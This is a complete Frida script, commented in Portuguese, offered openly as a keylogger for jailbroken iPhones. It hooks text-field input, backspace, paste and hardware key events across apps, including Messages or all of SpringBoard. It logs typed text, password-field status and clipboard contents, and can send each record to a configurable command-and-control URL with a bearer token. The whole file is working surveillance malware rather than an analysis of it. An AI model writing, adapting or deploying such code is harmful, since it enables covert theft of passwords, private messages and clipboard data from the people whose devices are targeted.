// frida-keylogger.js — captura de texto digitado em iOS com jailbreak (Frida)
// Uso (aparelho com frida-server e jailbreak):
//   frida -U -f com.apple.MobileSMS -l frida-keylogger.js --no-pause
//   frida -U -n SpringBoard -l frida-keylogger.js            (todos os apps)
// Config no topo: C2_URL (opcional) e TOKEN; vazio = so manda por send().
'use strict';

const C2_URL = '';       // ex.: 'https://seu.host/ingest'
const TOKEN = '';        // mesmo do c2.py
const ONLY_APPS = [];    // vazio = todos os processos

function now() {
    const d = new Date();
    return d.toISOString().replace(/\.\d+Z$/, 'Z');
}

function bundleId() {
    try {
        const b = ObjC.classes.NSBundle.mainBundle().bundleIdentifier();
        return b ? b.toString() : '';
    } catch (e) {
        return '';
    }
}

function post(rec) {
    if (!C2_URL) return;
    try {
        const NSURL = ObjC.classes.NSURL;
        const url = NSURL.URLWithString_(C2_URL);
        const req = ObjC.classes.NSMutableURLRequest.requestWithURL_(url);
        req.setHTTPMethod_('POST');
        req.setValue_forHTTPHeaderField_('application/json', 'Content-Type');
        req.setValue_forHTTPHeaderField_('Bearer ' + TOKEN, 'Authorization');
        const body = ObjC.classes.NSString.stringWithString_(JSON.stringify([rec])).dataUsingEncoding_(4);
        req.setHTTPBody_(body);
        ObjC.classes.NSURLSession.sharedSession().dataTaskWithRequest_completionHandler_(req, new ObjC.Block({
            retType: 'void',
            argTypes: ['object'],
            implementation: function () {}
        })).resume();
    } catch (e) {
        // silencioso: send() ja entregou
    }
}

function record(kind, self, text) {
    if (!text || !text.length) return;
    const app = bundleId();
    if (ONLY_APPS.length && ONLY_APPS.indexOf(app) === -1) return;
    let secure = false;
    let hint = '';
    try {
        secure = self.isKindOfClass_(ObjC.classes.UITextField) ? self.isSecureTextEntry() : false;
    } catch (e) {}
    try { hint = self.placeholder() ? self.placeholder().toString() : ''; } catch (e) {}
    const rec = {
        ts: now(),
        app: app,
        kind: kind,
        cls: self.$className,
        secure: secure,
        hint: hint,
        text: text
    };
    send(rec);
    post(rec);
}

function hook(className, selector, fn) {
    try {
        const cls = ObjC.classes[className];
        if (!cls) { console.log('[!] sem classe ' + className); return; }
        const m = cls[selector];
        if (!m) { console.log('[!] sem ' + className + ' ' + selector); return; }
        Interceptor.attach(m.implementation, {
            onEnter: function (args) {
                try { fn(this, args); } catch (e) { send({ err: '' + e }); }
            }
        });
        console.log('[+] ' + className + ' ' + selector);
    } catch (e) {
        console.log('[!] falhou ' + className + ' ' + selector + ': ' + e);
    }
}

function textFrom(args, idx) {
    try {
        if (args[idx].isNull()) return '';
        return new ObjC.Object(args[idx]).toString();
    } catch (e) {
        return '';
    }
}

function hookTextClass(className) {
    hook(className, '- insertText:', function (args) {
        const self = new ObjC.Object(args[0]);
        record('insert', self, textFrom(args, 2));
    });
    hook(className, '- deleteBackward', function (args) {
        const self = new ObjC.Object(args[0]);
        record('del', self, '<backspace>');
    });
    hook(className, '- paste:', function (args) {
        const self = new ObjC.Object(args[0]);
        try {
            const s = ObjC.classes.UIPasteboard.generalPasteboard().string();
            record('paste', self, s ? s.toString() : '');
        } catch (e) {}
    });
}

hookTextClass('UITextField');
hookTextClass('UITextView');

// Captura tambem teclas de hardware (se existir): -[UIApplication _handleKeyUIEvent:]
hook('UIApplication', '- _handleKeyUIEvent:', function (args) {
    try {
        const ev = new ObjC.Object(args[2]);
        const desc = ev.description().toString();
        send({ ts: now(), app: bundleId(), kind: 'keyevent', text: desc.slice(0, 200) });
    } catch (e) {}
});
